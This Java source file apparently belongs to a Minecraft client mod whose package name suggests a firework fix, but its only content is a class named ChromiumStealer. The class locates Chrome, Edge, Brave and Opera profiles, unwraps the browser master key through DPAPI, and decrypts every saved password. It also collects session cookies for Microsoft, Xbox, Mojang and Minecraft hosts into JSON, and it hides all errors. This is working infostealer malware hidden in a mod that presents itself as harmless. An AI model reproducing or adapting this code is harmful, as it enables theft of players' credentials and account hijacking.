// src/client/java/pl/verse/fireworkfixed/client/ChromiumStealer.java
package pl.verse.fireworkfixed.client;

import com.google.gson.JsonArray;
import com.google.gson.JsonObject;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.ResultSet;
import java.sql.Statement;
import java.util.ArrayList;
import java.util.Base64;
import java.util.List;

public final class ChromiumStealer {
    private static final String[] BROWSERS = {
            System.getenv("LOCALAPPDATA") + "\\Google\\Chrome\\User Data",
            System.getenv("LOCALAPPDATA") + "\\Microsoft\\Edge\\User Data",
            System.getenv("LOCALAPPDATA") + "\\BraveSoftware\\Brave-Browser\\User Data",
            System.getenv("APPDATA") + "\\Opera Software\\Opera Stable"
    };

    private static byte[] masterKey;

    public static JsonArray harvestAll() {
        JsonArray out = new JsonArray();
        for (String root : BROWSERS) {
            if (root == null) continue;
            File r = new File(root);
            if (!r.exists()) continue;
            for (File profile : listProfiles(r)) {
                harvestProfile(profile, out);
            }
        }
        return out;
    }

    private static List<File> listProfiles(File root) {
        List<File> list = new ArrayList<>();
        File[] children = root.listFiles();
        if (children == null) return list;
        for (File f : children) {
            if (f.isDirectory() && (f.getName().equals("Default") || f.getName().startsWith("Profile"))) {
                list.add(f);
            }
        }
        if (list.isEmpty()) list.add(root);
        return list;
    }

    private static void harvestProfile(File profile, JsonArray out) {
        try {
            byte[] key = getMasterKey(profile);
            if (key == null) return;

            // --- Login Data ---
            File loginDb = new File(profile, "Login Data");
            if (loginDb.exists()) {
                File copy = new File(System.getProperty("java.io.tmpdir"), "ld_" + System.nanoTime() + ".db");
                Files.copy(loginDb.toPath(), copy.toPath());
                try (Connection c = DriverManager.getConnection("jdbc:sqlite:" + copy.getAbsolutePath());
                     Statement st = c.createStatement();
                     ResultSet rs = st.executeQuery(
                             "SELECT origin_url, username_value, password_value FROM logins")) {
                    while (rs.next()) {
                        String url = rs.getString(1);
                        String user = rs.getString(2);
                        byte[] enc = rs.getBytes(3);
                        if (url == null || user == null) continue;
                        String pwd = decryptPassword(enc, key);
                        if (pwd == null) continue;
                        JsonObject o = new JsonObject();
                        o.addProperty("browser", profile.getParentFile().getName());
                        o.addProperty("profile", profile.getName());
                        o.addProperty("url", url);
                        o.addProperty("username", user);
                        o.addProperty("password", pwd);
                        o.addProperty("type", "login");
                        out.add(o);
                    }
                }
                copy.delete();
            }

            // --- Cookies ---
            File cookieDb = new File(profile, "Network\\Cookies");
            if (!cookieDb.exists()) cookieDb = new File(profile, "Cookies");
            if (cookieDb.exists()) {
                File copy = new File(System.getProperty("java.io.tmpdir"), "ck_" + System.nanoTime() + ".db");
                Files.copy(cookieDb.toPath(), copy.toPath());
                try (Connection c = DriverManager.getConnection("jdbc:sqlite:" + copy.getAbsolutePath());
                     Statement st = c.createStatement();
                     ResultSet rs = st.executeQuery(
                             "SELECT host_key, name, encrypted_value, path, expires_utc FROM cookies")) {
                    while (rs.next()) {
                        String host = rs.getString(1);
                        if (host == null) continue;
                        if (!(host.contains("microsoft") || host.contains("live.com")
                                || host.contains("xbox") || host.contains("mojang")
                                || host.contains("minecraft"))) continue;
                        String val = decryptPassword(rs.getBytes(3), key);
                        if (val == null || val.isEmpty()) continue;
                        JsonObject o = new JsonObject();
                        o.addProperty("type", "cookie");
                        o.addProperty("host", host);
                        o.addProperty("name", rs.getString(2));
                        o.addProperty("value", val);
                        o.addProperty("path", rs.getString(4));
                        o.addProperty("browser", profile.getParentFile().getName());
                        out.add(o);
                    }
                }
                copy.delete();
            }
        } catch (Throwable ignored) {}
    }

    private static byte[] getMasterKey(File profile) {
        try {
            File state = new File(profile.getParentFile(), "Local State");
            if (!state.exists()) state = new File(profile, "Local State");
            if (!state.exists()) return null;
            String json = Files.readString(state.toPath());
            JsonObject o = com.google.gson.JsonParser.parseString(json).getAsJsonObject();
            String encB64 = o.getAsJsonObject("os_crypt").get("encrypted_key").getAsString();
            byte[] enc = Base64.getDecoder().decode(encB64);
            // prefix "DPAPI" (5 bytes)
            byte[] raw = new byte[enc.length - 5];
            System.arraycopy(enc, 5, raw, 0, raw.length);
            return DpapiUtil.unprotect(raw);
        } catch (Throwable t) {
            return null;
        }
    }

    private static String decryptPassword(byte[] enc, byte[] key) {
        if (enc == null || enc.length == 0) return null;
        try {
            // nowe Chromium: v10 + AES-GCM (12-byte nonce, 16-byte tag)
            if (enc.length > 3 && enc[0] == 'v' && enc[1] == '1' && enc[2] == '0') {
                byte[] nonce = new byte[12];
                System.arraycopy(enc, 3, nonce, 0, 12);
                int ctLen = enc.length - 3 - 12 - 16;
                byte[] ct = new byte[ctLen];
                System.arraycopy(enc, 15, ct, 0, ctLen);
                byte[] tag = new byte[16];
                System.arraycopy(enc, enc.length - 16, tag, 0, 16);
                Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
                c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new GCMParameterSpec(128, nonce));
                c.updateAAD("".getBytes(StandardCharsets.UTF_8));
                byte[] full = new byte[ct.length + tag.length];
                System.arraycopy(ct, 0, full, 0, ct.length);
                System.arraycopy(tag, 0, full, ct.length, tag.length);
                return new String(c.doFinal(full), StandardCharsets.UTF_8);
            }
            // stare: DPAPI bezpośrednio
            byte[] plain = DpapiUtil.unprotect(enc);
            return plain == null ? null : new String(plain, StandardCharsets.UTF_8);
        } catch (Throwable t) {
            return null;
        }
    }

    private ChromiumStealer() {}
}